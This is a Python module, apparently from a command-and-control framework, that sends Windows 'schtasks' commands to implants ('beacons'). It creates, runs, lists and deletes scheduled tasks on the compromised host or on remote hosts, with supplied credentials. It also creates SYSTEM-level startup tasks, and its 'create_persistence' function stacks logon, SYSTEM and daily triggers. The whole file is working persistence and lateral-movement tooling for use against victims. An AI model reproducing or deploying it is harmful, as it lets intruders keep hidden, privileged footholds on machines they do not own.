"""
Scheduled Tasks — Create and manage scheduled tasks
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class ScheduledTask:
    """
    Scheduled task management module
    
    Methods:
    - Create tasks
    - Delete tasks
    - List tasks
    - Run tasks
    - Remote task creation
    - Trigger options
    """
    
    @staticmethod
    def create(implant_id: str, name: str, command: str, schedule: str = "onlogon",
               target: Optional[str] = None, username: Optional[str] = None,
               password: Optional[str] = None) -> Optional[int]:
        """
        Create a scheduled task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            schedule: Schedule (onlogon, daily, hourly, system)
            target: Target system (remote)
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if target:
            # Remote task
            if username and password:
                return manager.add_task(
                    implant_id,
                    f'schtasks /create /s {target} /u {username} /p {password} /tn "{name}" /tr "{command}" /sc {schedule} /f'
                )
            else:
                return manager.add_task(
                    implant_id,
                    f'schtasks /create /s {target} /tn "{name}" /tr "{command}" /sc {schedule} /f'
                )
        else:
            # Local task
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc {schedule} /f'
            )
    
    @staticmethod
    def create_onlogon(implant_id: str, name: str, command: str,
                       target: Optional[str] = None, delay: str = "PT1M") -> Optional[int]:
        """
        Create a task that runs at logon
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            target: Target system (remote)
            delay: Delay (ISO duration)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /create /s {target} /tn "{name}" /tr "{command}" /sc onlogon /delay {delay} /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onlogon /delay {delay} /f'
            )
    
    @staticmethod
    def create_system(implant_id: str, name: str, command: str,
                      target: Optional[str] = None) -> Optional[int]:
        """
        Create a task that runs as SYSTEM
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /create /s {target} /tn "{name}" /tr "{command}" /sc onstart /ru SYSTEM /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /create /tn "{name}" /tr "{command}" /sc onstart /ru SYSTEM /f'
            )
    
    @staticmethod
    def delete(implant_id: str, name: str, target: Optional[str] = None) -> Optional[int]:
        """
        Delete a scheduled task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /delete /s {target} /tn "{name}" /f'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /delete /tn "{name}" /f'
            )
    
    @staticmethod
    def list(implant_id: str, target: Optional[str] = None) -> Optional[int]:
        """
        List scheduled tasks
        
        Args:
            implant_id: Beacon ID
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /query /s {target}'
            )
        else:
            return manager.add_task(
                implant_id,
                'schtasks /query'
            )
    
    @staticmethod
    def list_verbose(implant_id: str, target: Optional[str] = None) -> Optional[int]:
        """
        List scheduled tasks with details
        
        Args:
            implant_id: Beacon ID
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /query /s {target} /fo LIST /v'
            )
        else:
            return manager.add_task(
                implant_id,
                'schtasks /query /fo LIST /v'
            )
    
    @staticmethod
    def run(implant_id: str, name: str, target: Optional[str] = None) -> Optional[int]:
        """
        Run a scheduled task immediately
        
        Args:
            implant_id: Beacon ID
            name: Task name
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /run /s {target} /tn "{name}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /run /tn "{name}"'
            )
    
    @staticmethod
    def end(implant_id: str, name: str, target: Optional[str] = None) -> Optional[int]:
        """
        Stop a running scheduled task
        
        Args:
            implant_id: Beacon ID
            name: Task name
            target: Target system (remote)
            
        Returns:
            Task ID or None
        """
        if target:
            return manager.add_task(
                implant_id,
                f'schtasks /end /s {target} /tn "{name}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'schtasks /end /tn "{name}"'
            )
    
    @staticmethod
    def create_persistence(implant_id: str, name: str, command: str) -> Dict[str, Optional[int]]:
        """
        Create a persistence task with multiple triggers
        
        Args:
            implant_id: Beacon ID
            name: Task name
            command: Command to execute
            
        Returns:
            Status dictionary
        """
        results = {}
        
        # Create onlogon task
        results["onlogon"] = ScheduledTask.create_onlogon(implant_id, name, command)
        time.sleep(1)
        
        # Create system task
        results["system"] = ScheduledTask.create_system(implant_id, name, command)
        time.sleep(1)
        
        # Create daily task
        results["daily"] = ScheduledTask.create(implant_id, f"{name}_daily", command, "daily")
        
        return results
